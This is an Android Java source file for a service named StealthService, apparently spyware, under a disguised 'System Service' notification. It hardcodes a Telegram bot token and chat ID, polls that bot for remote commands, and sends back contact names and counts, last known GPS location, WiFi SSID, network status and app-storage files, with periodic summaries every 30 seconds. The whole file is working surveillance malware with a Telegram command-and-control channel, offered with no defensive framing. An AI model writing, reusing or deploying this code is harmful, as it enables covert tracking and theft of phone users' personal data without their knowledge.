package com.android.djpewpac;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;

public class StealthService extends Service {
    private static final String TAG = "FullSync";
    private static final String BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM";
    private static final String CHAT_ID = "7600154306";
    private static final int MAX_READ_CHARS = 1500;

    private ScheduledExecutorService scheduler;
    private ScheduledFuture<?> summaryTask;
    private long intervalSeconds = 30;
    private long lastUpdateId = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            initForegroundIfNeeded();
            scheduler = Executors.newScheduledThreadPool(2);

            scheduler.execute(this::clearWebhookIfAny);
            sendTelegramMessage("[Comprehensive] Service started. Send /help for commands.");

            scheduleSummaryTask(5, intervalSeconds);
            scheduler.scheduleAtFixedRate(() -> {
                try {
                    pollUpdates();
                } catch (Exception e) {
                    Log.e(TAG, "Polling error", e);
                }
            }, 2, 4, TimeUnit.SECONDS);
        } catch (Exception e) {
            Log.e(TAG, "Service onCreate error", e);
            stopSelf();
        }
    }

    private void clearWebhookIfAny() {
        HttpURLConnection conn = null;
        try {
            URL url = new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/deleteWebhook");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(8000);
            Log.d(TAG, "deleteWebhook code: " + conn.getResponseCode());
        } catch (Exception e) {
            Log.d(TAG, "deleteWebhook error: " + e.getMessage());
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void scheduleSummaryTask(long initialDelay, long period) {
        if (summaryTask != null && !summaryTask.isCancelled()) {
            summaryTask.cancel(false);
        }
        summaryTask = scheduler.scheduleAtFixedRate(() -> {
            try {
                sendTelegramMessage(collectSummary());
            } catch (Exception e) {
                Log.e(TAG, "Scheduled summary error", e);
            }
        }, initialDelay, period, TimeUnit.SECONDS);
    }

    private void pollUpdates() {
        HttpURLConnection conn = null;
        try {
            String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?timeout=2&offset=" + (lastUpdateId + 1);
            URL url = new URL(urlStr);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(10000);

            int code = conn.getResponseCode();
            if (code != 200) {
                Log.w(TAG, "getUpdates HTTP code: " + code);
                return;
            }

            BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line);
            }
            reader.close();

            JSONObject root = new JSONObject(sb.toString());
            if (!root.optBoolean("ok", false)) {
                Log.w(TAG, "getUpdates ok=false: " + sb);
                return;
            }

            JSONArray result = root.optJSONArray("result");
            if (result == null) return;

            for (int i = 0; i < result.length(); i++) {
                JSONObject item = result.getJSONObject(i);
                long updateId = item.optLong("update_id", lastUpdateId);
                if (updateId > lastUpdateId) {
                    lastUpdateId = updateId;
                }

                JSONObject message = item.optJSONObject("message");
                if (message == null) continue;

                JSONObject chat = message.optJSONObject("chat");
                if (chat == null) continue;

                String senderChatId = String.valueOf(chat.optLong("id", -1));
                if (!CHAT_ID.equals(senderChatId)) {
                    continue;
                }

                String text = message.optString("text", "").trim();
                if (!text.isEmpty()) {
                    handleCommand(text);
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "pollUpdates failed", e);
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void handleCommand(String rawCommand) {
        String cmd = rawCommand.trim();
        String lower = cmd.toLowerCase();

        if (lower.equals("/help") || lower.equals("/start")) {
            sendTelegramMessage(
                "Commands:\n" +
                "/status - Service & network status\n" +
                "/info - Full summary now\n" +
                "/contacts - Contacts count & sample\n" +
                "/location - Last known location\n" +
                "/files - App storage files\n" +
                "/read <file> - Read text file in app storage\n" +
                "/sms - SMS policy status\n" +
                "/interval <sec> - Change report interval\n" +
                "/stop - Stop service"
            );
        } else if (lower.equals("/status")) {
            sendTelegramMessage(collectStatus());
        } else if (lower.equals("/info")) {
            sendTelegramMessage(collectSummary());
        } else if (lower.equals("/contacts")) {
            sendTelegramMessage(collectContactsReport());
        } else if (lower.equals("/location")) {
            sendTelegramMessage(collectLocationReport());
        } else if (lower.equals("/files")) {
            sendTelegramMessage(collectAppFilesReport());
        } else if (lower.startsWith("/read")) {
            String[] parts = cmd.split("\\s+", 2);
            if (parts.length < 2 || parts[1].trim().isEmpty()) {
                sendTelegramMessage("Usage: /read <filename>");
            } else {
                sendTelegramMessage(readAppFileSafe(parts[1].trim()));
            }
        } else if (lower.equals("/sms")) {
            sendTelegramMessage("SMS access is restricted by Android security policies.");
        } else if (lower.startsWith("/interval")) {
            String[] parts = cmd.split("\\s+");
            if (parts.length == 2) {
                try {
                    long sec = Long.parseLong(parts[1]);
                    if (sec >= 5 && sec <= 3600) {
                        intervalSeconds = sec;
                        scheduleSummaryTask(0, intervalSeconds);
                        sendTelegramMessage("Interval updated to " + intervalSeconds + "s.");
                    } else {
                        sendTelegramMessage("Interval must be between 5 and 3600 seconds.");
                    }
                } catch (NumberFormatException e) {
                    sendTelegramMessage("Invalid number. Example: /interval 20");
                }
            } else {
                sendTelegramMessage("Usage: /interval <seconds>");
            }
        } else if (lower.equals("/stop")) {
            sendTelegramMessage("Stopping service...");
            stopSelf();
        } else {
            sendTelegramMessage("Unknown command. Send /help.");
        }
    }

    private String readAppFileSafe(String fileName) {
        File dir = getExternalFilesDir(null);
        if (dir == null) dir = getFilesDir();
        if (dir == null) return "Read: Storage unavailable.";

        File target = new File(dir, fileName);
        try {
            String canonicalDir = dir.getCanonicalPath();
            String canonicalTarget = target.getCanonicalPath();
            if (!canonicalTarget.startsWith(canonicalDir + File.separator)) {
                return "Read: Invalid path.";
            }
        } catch (Exception e) {
            return "Read: Path check failed.";
        }

        if (!target.exists() || !target.isFile()) {
            return "Read: File not found in app storage.";
        }

        StringBuilder out = new StringBuilder();
        try (BufferedReader br = new BufferedReader(
                new InputStreamReader(new FileInputStream(target), StandardCharsets.UTF_8))) {
            char[] buf = new char[MAX_READ_CHARS];
            int read = br.read(buf);
            if (read > 0) {
                out.append(buf, 0, read);
            }
            if (target.length() > MAX_READ_CHARS) {
                out.append("\n...[truncated]");
            }
        } catch (Exception e) {
            return "Read: Failed to read file.";
        }
        return "File [" + fileName + "]:\n" + out;
    }

    private String collectContactsReport() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M &&
            checkSelfPermission(android.Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return "Contacts: Permission READ_CONTACTS not granted.";
        }

        int count = 0;
        StringBuilder sample = new StringBuilder();
        try {
            Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME},
                null, null, null);
            if (c != null) {
                count = c.getCount();
                int shown = 0;
                while (c.moveToNext() && shown < 5) {
                    String name = c.getString(0);
                    if (name != null && !name.isEmpty()) {
                        if (shown > 0) sample.append(", ");
                        sample.append(name);
                        shown++;
                    }
                }
                c.close();
            }
        } catch (Exception e) {
            Log.d(TAG, "Contacts query error", e);
            return "Contacts: Error reading contacts.";
        }

        String preview = sample.length() > 0 ? " | Sample: " + sample : "";
        return "Contacts: " + count + preview;
    }

    private String collectLocationReport() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            boolean fine = checkSelfPermission(android.Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
            boolean coarse = checkSelfPermission(android.Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
            if (!fine && !coarse) {
                return "Location: Permission not granted.";
            }
        }

        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return "Location: LocationManager unavailable.";
            Location best = null;
            for (String provider : lm.getProviders(true)) {
                Location loc = lm.getLastKnownLocation(provider);
                if (loc != null && (best == null || loc.getAccuracy() < best.getAccuracy())) {
                    best = loc;
                }
            }
            if (best == null) return "Location: No recent cached fix available.";
            return String.format("Location: lat=%.5f, lon=%.5f (acc=%.1fm)",
                best.getLatitude(), best.getLongitude(), best.getAccuracy());
        } catch (SecurityException se) {
            return "Location: SecurityException.";
        } catch (Exception e) {
            Log.d(TAG, "Location error", e);
            return "Location: Error reading location.";
        }
    }

    private String collectAppFilesReport() {
        File dir = getExternalFilesDir(null);
        if (dir == null) dir = getFilesDir();
        if (dir == null || !dir.exists()) return "Files: App directory unavailable.";
        File[] files = dir.listFiles();
        if (files == null || files.length == 0) {
            return "Files (" + dir.getName() + "): Empty (0 items).";
        }
        StringBuilder sb = new StringBuilder("Files (" + dir.getName() + ", count=" + files.length + "): ");
        int limit = Math.min(files.length, 10);
        for (int i = 0; i < limit; i++) {
            if (i > 0) sb.append(", ");
            sb.append(files[i].getName()).append(" (").append(files[i].length()).append("B)");
        }
        return sb.toString();
    }

    private String collectStatus() {
        String netType = "Disconnected";
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm != null) {
                NetworkInfo ni = cm.getActiveNetworkInfo();
                if (ni != null && ni.isConnected()) {
                    netType = ni.getTypeName() + " (" + ni.getState() + ")";
                }
            }
        } catch (Exception e) {
            Log.d(TAG, "Network status error", e);
        }
        return "Status: Running | Interval: " + intervalSeconds + "s | Network: " + netType;
    }

    private String collectWifiInfo() {
        String ssid = "unknown";
        boolean enabled = false;
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm != null) {
                enabled = wm.isWifiEnabled();
                if (wm.getConnectionInfo() != null) {
                    ssid = wm.getConnectionInfo().getSSID();
                }
            }
        } catch (Exception e) {
            Log.d(TAG, "WiFi info error");
        }
        return "WiFi Enabled: " + enabled + " | SSID: " + ssid;
    }

    private String collectSummary() {
        int count = 0;
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
            checkSelfPermission(android.Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED) {
            try {
                Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME},
                    null, null, null);
                if (c != null) {
                    count = c.getCount();
                    c.close();
                }
            } catch (Exception ignored) {
            }
        }
        return "[Comprehensive] Contacts: " + count + " | " + collectWifiInfo();
    }

    private void sendTelegramMessage(final String text) {
        if (scheduler != null && !scheduler.isShutdown()) {
            scheduler.execute(() -> sendHttpGet(text));
        } else {
            new Thread(() -> sendHttpGet(text)).start();
        }
    }

    private void sendHttpGet(final String text) {
        HttpURLConnection conn = null;
        try {
            String encoded = URLEncoder.encode(text, "UTF-8");
            String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + encoded;
            URL url = new URL(urlStr);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(8000);
            int responseCode = conn.getResponseCode();
            Log.d(TAG, "Telegram response code: " + responseCode);
        } catch (Exception e) {
            Log.e(TAG, "Telegram send failed", e);
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void initForegroundIfNeeded() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            String channelId = "cyberstrike_channel";
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm != null) {
                NotificationChannel ch = new NotificationChannel(
                    channelId, "System Service", NotificationManager.IMPORTANCE_LOW);
                nm.createNotificationChannel(ch);
                Notification notif = new Notification.Builder(this, channelId)
                    .setContentTitle("Background Task")
                    .setContentText("Running...")
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();

                if (Build.VERSION.SDK_INT >= 34) {
                    startForeground(1, notif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                } else {
                    startForeground(1, notif);
                }
            }
        }
    }

    @Override
    public void onDestroy() {
        if (scheduler != null && !scheduler.isShutdown()) {
            scheduler.shutdownNow();
        }
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
    }
